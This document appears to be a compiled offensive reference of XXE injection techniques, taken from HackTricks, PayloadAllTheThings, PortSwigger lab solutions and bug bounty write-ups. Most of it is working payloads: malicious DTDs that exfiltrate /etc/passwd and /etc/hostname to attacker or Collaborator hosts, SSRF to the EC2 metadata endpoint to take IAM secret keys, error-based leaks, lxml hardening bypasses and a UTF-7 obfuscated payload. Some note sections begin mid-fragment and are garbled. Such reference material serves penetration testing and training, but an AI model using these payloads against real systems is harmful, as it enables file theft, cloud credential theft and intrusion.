# XXE — Techniques

12 step-by-step write-ups.

## Jar: protocol

**Target:** N/A (reference: HACKTRICKS)

The **jar** protocol is made accessible exclusively within **Java applications**. It is designed to enable file access within a **PKZIP** archive (e.g., `.zip`, `.jar`, etc.), catering to both local and remote files.

```
jar:file:///var/myarchive.zip!/file.txt
jar:https://download.host.com/myarchive.zip!/file.txt
```

> [!CAUTION]
> To be able to access files inside PKZIP files is **super useful to abuse XXE via system DTD files.** Check [this section to learn how to abuse system DTD files](xxe-xee-xml-external-entity.md#error-based-system-dtd).

The process behind accessing a file within a PKZIP archive via the jar protocol involves several steps:

1. An HTTP request is made to download the zip archive from a specified location, such as `https://download.website.com/archive.zip`.
2. The HTTP response containing the archive is stored temporarily on the system, typically in a location like `/tmp/...`.
3. The archive is then extracted to access its contents.
4. The specific file within the archive, `file.zip`, is read.
5. After the operation, any temporary files created during this process are deleted.

An interesting technique to interrupt this process at the second step involves keeping the server connection open indefinitely when serving the archive file. Tools available at [this repository](https://github.com/GoSecure/xxe-workshop/tree/master/24_write_xxe/solution) can be utilized for this purpose, including a Python server (`slow_http_server.py`) and a Java server (`slowserver.jar`).

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "jar:http://attacker.com:8080/evil.zip!/evil.dtd">]>
<foo>&xxe;</foo>
```

> [!CAUTION]
> Writing files in a temporary directory can help to **escalate another vulnerability that involves a path traversal** (such as local file include, template injection, XSLT RCE, deserialization, etc).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Malicious DTD Example:

**Target:** N/A (reference: HACKTRICKS)

The structure is as follows:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY % exfiltrate SYSTEM 'http://web-attacker.com/?x=%file;'>">
%eval;
%exfiltrate;
```

The steps executed by this DTD include:

1. **Definition of Parameter Entities:**
   - An XML parameter entity, `%file`, is created, reading the content of the `/etc/hostname` file.
   - Another XML parameter entity, `%eval`, is defined. It dynamically declares a new XML parameter entity, `%exfiltrate`. The `%exfiltrate` entity is set to make an HTTP request to the attacker's server, passing the content of the `%file` entity within the query string of the URL.
2. **Execution of Entities:**
   - The `%eval` entity is utilized, leading to the execution of the dynamic declaration of the `%exfiltrate` entity.
   - The `%exfiltrate` entity is then used, triggering an HTTP request to the specified URL with the file's contents.

The attacker hosts this malicious DTD on a server under their control, typically at a URL like `http://web-attacker.com/malicious.dtd`.

**XXE Payload:** To exploit a vulnerable application, the attacker sends an XXE payload:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://web-attacker.com/malicious.dtd"> %xxe;]>
<stockCheck><productId>3;</productId><storeId>1</storeId></stockCheck>
```

This payload defines an XML parameter entity `%xxe` and incorporates it within the DTD. When processed by an XML parser, this payload fetches the external DTD from the attacker's server. The parser then interprets the DTD inline, executing the steps outlined in the malicious DTD and leading to the exfiltration of the `/etc/hostname` file to the attacker's server.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Exploiting lxml < 5.4.0

**Target:** N/A (reference: HACKTRICKS)

1. Identify or create a *local* DTD on disk that defines an **undefined** parameter entity (e.g. `%config_hex;`).
2. Craft an internal DTD that:
   * Loads the local DTD with `<!ENTITY % local_dtd SYSTEM "file:///tmp/xml/config.dtd">`.
   * Redefines the undefined entity so that it:
     - Reads the target file (`<!ENTITY % flag SYSTEM "file:///tmp/flag.txt">`).
     - Builds another parameter entity that refers to an **invalid path** containing the `%flag;` value and triggers a parser error (`<!ENTITY % eval "<!ENTITY % error SYSTEM 'file:///aaa/%flag;'>">`).
3. Finally expand `%local_dtd;` and `%eval;` so that the parser encounters `%error;`, fails to open `/aaa/<FLAG>` and leaks the flag inside the thrown exception – which is often returned to the user by the application.

```xml
<!DOCTYPE colors [
  <!ENTITY % local_dtd SYSTEM "file:///tmp/xml/config.dtd">
  <!ENTITY % config_hex '
    <!ENTITY % flag SYSTEM "file:///tmp/flag.txt">
    <!ENTITY % eval "<!ENTITY % error SYSTEM 'file:///aaa/%flag;'>">
  %eval;'>
  %local_dtd;
]>
```
When the application prints the exception the response contains:
```
Error : failed to load external entity "file:///aaa/FLAG{secret}"
```

> [!TIP]
> If the parser complains about `%`/`&` characters inside the internal subset, double-encode them (`&#x26;#x25;` ⇒ `%`) to delay expansion.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Bypassing the lxml 5.4.0 hardening (libxml2 still vulnerable)

**Target:** N/A (reference: HACKTRICKS)

`lxml` ≥ 5.4.0 forbids *error* parameter entities like the one above, but **libxml2** still allows them to be embedded in a *general* entity.  The trick is to:
1. Read the file into a parameter entity `%file`.
2. Declare another parameter entity that builds a **general** entity `c` whose SYSTEM identifier uses a *non-existent protocol* such as `meow://%file;`.
3. Place `&c;` in the XML body.  When the parser tries to dereference `meow://…` it fails and reflects the full URI – including the file contents – in the error message.

```xml
<!DOCTYPE colors [
  <!ENTITY % a '
    <!ENTITY % file SYSTEM "file:///tmp/flag.txt">
    <!ENTITY % b "<!ENTITY c SYSTEM 'meow://%file;'>">
  '>
  %a; %b;
]>
<colors>&c;</colors>
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Xxe

**Target:** N/A (reference: NOTES)

//etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text></svg>

Lab: Exploiting XXE using external entities to retrieve files
This lab has a "Check stock" feature that parses XML input and returns any unexpected values in the response.
To solve the lab, inject an XML external entity to retrieve the contents of the /etc/passwd file.
1. Visit a product page, click "Check stock", and intercept the resulting POST request in Burp Suite.
2. Insert the following external entity
	<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
3. Replace the productId number with a reference to the external entity:
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
Lab: Exploiting XXE to perform SSRF attacks
This lab has a "Check stock" feature that parses XML input and returns any unexpected values in the response.
The lab server is running a (simulated) EC2 metadata endpoint at the default URL, which is http://169.254.169.254/. This endpoint can be used to retrieve data about the instance, some of which might be sensitive.
To solve the lab, exploit the XXE vulnerability to perform an SSRF attack that obtains the server's IAM secret access key from the EC2 metadata endpoint.
1. Visit a product page, click "Check stock", and intercept the resulting POST request in Burp Suite.
2. Insert the following external entity definition in between the XML declaration and the stockCheck element.
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
3. Replace the productId number with a reference to the external entity: &xxe;. The response should contain "Invalid product ID:" followed by the response from the metadata endpoint, which will initially be a folder name.
4. Iteratively update the URL in the DTD to explore the API until you reach /latest/meta-data/iam/security-credentials/admin. This should return JSON containing the SecretAccessKey.
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
Lab: Blind XXE with out-of-band interaction
This lab has a "Check stock" feature that parses XML input but does not display the result.
You can detect the blind XXE vulnerability by triggering out-of-band interactions with an external domain.
To solve the lab, use an external entity to make the XML parser issue a DNS lookup and HTTP request to Burp Collaborator.
1. Visit a product page, click "Check stock" and intercept the resulting POST request in Burp Suite Professional.
2. Insert the following external entity definition in between the XML declaration and the stockCheck element. Right-click and select "Insert Collaborator payload" to insert a Burp Collaborator subdomain where indicated:
	<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN"> ]>
3. Replace the productId number with a reference to the external entity: &xxe;
4. Go to the Collaborator tab, and click "Poll now". If you don't see any interactions listed, wait a few seconds and try again. You should see some DNS and HTTP interactions that were initiated by the application as the result of your payload.
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://qxrd5w6ibw149pasdgwmnsmbd2jt7lva.oastify.com"> ]><stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
Lab: Blind XXE with out-of-band interaction via XML parameter entities
This lab has a "Check stock" feature that parses XML input, but does not display any unexpected values, and blocks requests containing regular external entities.
To solve the lab, use a parameter entity to make the XML parser issue a DNS lookup and HTTP request to Burp Collaborator.
1. Visit a product page, click "Check stock" and intercept the resulting POST request in Burp Suite Professional.
2. Insert the following external entity definition in between the XML declaration and the stockCheck element. Right-click and select "Insert Collaborator payload" to insert a Burp Collaborator subdomain where indicated:
	<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN"> %xxe; ]>
3. Go to the Collaborator tab, and click "Poll now". If you don't see any interactions listed, wait a few seconds and try again. You should see some DNS and HTTP interactions that were initiated by the application as the result of your payload.
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://hk54snt9ynovwgxj07jdaj920t6kudi2.oastify.com"> %xxe; ]><stockCheck><productId>2</productId><storeId>1</storeId></stockCheck>
Lab: Exploiting blind XXE to exfiltrate data using a malicious external DTD
This lab has a "Check stock" feature that parses XML input but does not display the result.
To solve the lab, exfiltrate the contents of the /etc/hostname file.
1. exploit.dtd hosted on a malicious server:-
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://tyvg6z7lcz27asbvejxpovnee5kw8wwl.oastify.com/?x=%file;'>">
%eval;
%exfil;
2. You need to exploit the stock checker feature by adding a parameter entity referring to the malicious DTD. First, visit a product page, click "Check stock", and intercept the resulting POST request in Burp Suite.
3. Insert the following external entity definition in between the XML declaration and the stockCheck element:
	<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://malicious-server/exploit.dtd"> %xxe;]
4. You should see some DNS and HTTP interactions that were initiated by the application as the result of your payload. The HTTP interaction could contain the contents of the /etc/hostname file.

…
Root cause: N/A (reference technique, no target context)

---

## Xxe

**Target:** N/A (reference: NOTES)

f="file:///etc/passwd"/></foo>
productId=<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
&storeId=1
Lab: Exploiting XXE via image file upload

**SSRF Test**
<?xml version="1.0"?>
<!DOCTYPE foo [  
<!ELEMENT foo (#ANY)>
<!ENTITY xxe SYSTEM "https://www.example.com/text.txt">]><foo>&xxe;</foo>
**Access Control bypass (loading restricted resources - PHP example)**
<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY ac SYSTEM "php://filter/read=convert.base64-encode/resource=http://example.com/viewlog.php">]>
<foo><result>&ac;</result></foo>
**LFI Test**
<?xml version="1.0"?>
<!DOCTYPE foo [  
<!ELEMENT foo (#ANY)>
<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>
**Blind LFI test (when first case doesn't return anything)**
<?xml version="1.0"?>
<!DOCTYPE foo [
<!ELEMENT foo (#ANY)>
<!ENTITY % xxe SYSTEM "file:///etc/passwd">
<!ENTITY blind SYSTEM "https://www.example.com/?%xxe;">]><foo>&blind;</foo>
**XXE UTF-7**
<?xml version="1.0" encoding="UTF-7"?>
+ADwAIQ-DOCTYPE foo+AFs +ADwAIQ-ELEMENT foo ANY +AD4
+ADwAIQ-ENTITY xxe SYSTEM +ACI-http://hack-r.be:1337+ACI +AD4AXQA+
+ADw-foo+AD4AJg-xxe+ADsAPA-/foo+AD4
XXE
1. change password func -> JSON
2. converted to XML -> 200 OK
3. created dtd file on my ec2 and started webserver on port 80
4. crafted a XXE payload!
Root cause: N/A (reference technique, no target context)

---

## Error Based - Using Remote DTD

**Target:** N/A (reference: PATT)

**Payload to trigger the XXE**:

```xml
<?xml version="1.0" ?>
<!DOCTYPE message [
    <!ENTITY % ext SYSTEM "http://[ATTACKER.DOMAIN.TLD]/ext.dtd">
    %ext;
]>
<message></message>
```

**Content of ext.dtd**:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

**Alternative content of ext.dtd**:

```xml
<!ENTITY % data SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; leak SYSTEM '%data;:///'>">
%eval;
%leak;
```

Let's break down the payload:

1. `<!ENTITY % file SYSTEM "file:///etc/passwd">`
  This line defines an external entity named file that references the content of the file /etc/passwd (a Unix-like system file containing user account details).
2. `<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">`
  This line defines an entity eval that holds another entity definition. This other entity (error) is meant to reference a nonexistent file and append the content of the file entity (the `/etc/passwd` content) to the end of the file path. The `&#x25;` is a URL-encoded '`%`' used to reference an entity inside an entity definition.
3. `%eval;`
  This line uses the eval entity, which causes the entity error to be defined.
4. `%error;`
  Finally, this line uses the error entity, which attempts to access a nonexistent file with a path that includes the content of `/etc/passwd`. Since the file doesn't exist, an error will be thrown. If the application reports back the error to the user and includes the file path in the error message, then the content of `/etc/passwd` would be disclosed as part of the error message, revealing sensitive information.
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## XXE Injection — External Entity to Retrieve Files

**Target:** N/A (reference: personal security KB)

1. Find XML-consuming endpoints: SOAP, REST with XML bodies, file upload (SVG/DOCX/XLSX), stock checks, search
2. Confirm XML parsing: send malformed XML → look for XML parse errors
3. Test classic in-band: inject DOCTYPE + SYSTEM entity referencing file:///etc/passwd
4. If entities blocked: try XInclude (<xi:include>) — works without DOCTYPE control
5. If not reflected: try blind XXE via out-of-band — external DTD on exploit server/Collaborator
6. If external DTD blocked: try local DTD repurposing (file:///usr/share/yelp/dtd/docbookx.dtd, override ISOamso)
7. Error-based: DTD chain forces FileNotFoundException containing file contents in error response
8. Check SVG upload — upload SVG with XXE in <text> element, rasterizer resolves entities
9. Escalate: read sensitive files (/etc/passwd, app config, source code, .ssh/id_rsa)
10. Chain to SSRF: SYSTEM entity pointing to http:// instead of file://

Root cause: N/A (reference technique, no target context)

---

## Methodology

**Target:** N/A (reference: personal KB)

1. Find XML-consuming endpoints (file upload, API with XML body, SOAP)
2. Test if parser resolves custom entities
3. Try classic file read (`file:///etc/passwd`)
4. If not reflected, test blind OOB via DNS/HTTP callback
5. If fully blind and no OOB, try error-based with local DTD
6. Try XInclude for cases where you don't control the XML root
7. Check exotic file formats: SVG, DOCX, XLSX, PDF

Root cause: N/A (reference technique, no target context)

---

## Out-of-band XXE to internal port scan to file read (P1)

**Target:** Paid bug bounty program (redacted)

**Severity/Bounty:** P1

1. Recon with Shodan: collect the program's IPs and look for XML-accepting endpoints; compare responses for content-length differences.
2. Classic XXE payloads only return errors. Test SSRF through the parser to a Burp Collaborator - nothing.
3. Switch to a `PUBLIC` external entity (SYSTEM is an equivalent) pointing at the Collaborator URL - an HTTP interaction arrives, confirming XXE.
4. Escalate to an internal port scan: request `http://127.0.0.1:<port>` and compare `Connection refused` against open ports; scanning the top 10,000 ports yields live services (P3).
5. Go OOB for file read: host a malicious DTD, reference it from the entity, and exfiltrate a single-line file such as `/etc/hostname` to the Collaborator (P1).
Root cause: The XML parser resolves external entities and performs outbound requests, with no entity resolution disabled and no egress restriction.

> Source: https://0xmahmoudjo0.medium.com/exploiting-out-of-band-xxe-in-the-wild-16fc6dad9ee2

---

## An XML activation endpoint parsed a `platform` element and resolved external entities

**Target:** Public bug bounty program (device activation API)

**Severity/Bounty:** High (XXE on an unauthenticated XML endpoint)

1. While walking the endpoints, note `/ns/moregaserver/availability` and its sibling `/ns/moregaserver/activate` - the response is XML, so the server accepts XML input.
2. Work out the schema by sending a plain document: `POST /ns/moregaserver/activate` with `Content-Type: application/xml;charset=UTF-8` and the body `<root><accountId>1</accountId><friendlyName>1</friendlyName><version>1</version><hardwareId>1</hardwareId><platform>test</platform></root>`.
3. The `platform` element is the injectable one - it is parsed and reflected, so external entities are resolved.
4. Confirm with a classic XXE: a DOCTYPE with an external entity pointing at `file:///etc/passwd` (or an out-of-band listener) inside the `platform` value, and check the response for the entity's content.
5. Report it as XXE on an unauthenticated endpoint, and note the impact: local file read, SSRF through entity resolution, and DoS via entity expansion (billion laughs) - check whether the parser allows external DTDs at all.
Root cause: The XML parser behind the activation endpoint resolved external entities inside a user-supplied element, so an unauthenticated caller could read local files and make the server issue outbound requests.

> Source: https://medium.com/@medz20876/discovering-and-exploiting-a-xml-external-entity-xxe-vulnerability-in-a-public-bug-bounty-program-88bd35dd1095

---

## Blind XXE confirmed out of band, then used to pull the AWS instance metadata

**Target:** Public bug bounty program (XML endpoint)

**Severity/Bounty:** High (AWS metadata and local files)

1. Find an endpoint that answers XML and accepts XML input (`Accept: application/xml` in the response is the hint).
2. Classic XXE payloads do not change the body, so the vulnerability looks weak - but the classic out-of-band probe does: `<!DOCTYPE foo SYSTEM "http://SERVER:443/">` and your listener receives the callback, which proves the parser resolves external entities.
3. Move to a parameter-entity DTD hosted on your own server (`aws.dtd`), because a blind channel cannot carry the payload in the document itself.
4. In the DTD, define an entity that fetches `http://169.254.169.254/latest/meta-data/local-hostname` and one that exfiltrates the file content to your server; the parsed entity values are sent back to you out of band.
5. The metadata answers with the instance role credentials - a full escalation path, since the goal of an XXE in the cloud is not the file but the role.
6. Report with the callback evidence and the DTD, and note that the fix is to disable external entities and DTD processing entirely (`FEATURE_SECURE_PROCESSING`, no external general/parameter entities).
Root cause: The XML parser resolved external entities and honoured external DTDs, which allowed out-of-band exfiltration of local files and of the cloud instance metadata.

> Source: https://medium.com/@mohamedtaha_42562/exploiting-blind-xxe-going-out-of-band-f04e3c1ea7ef
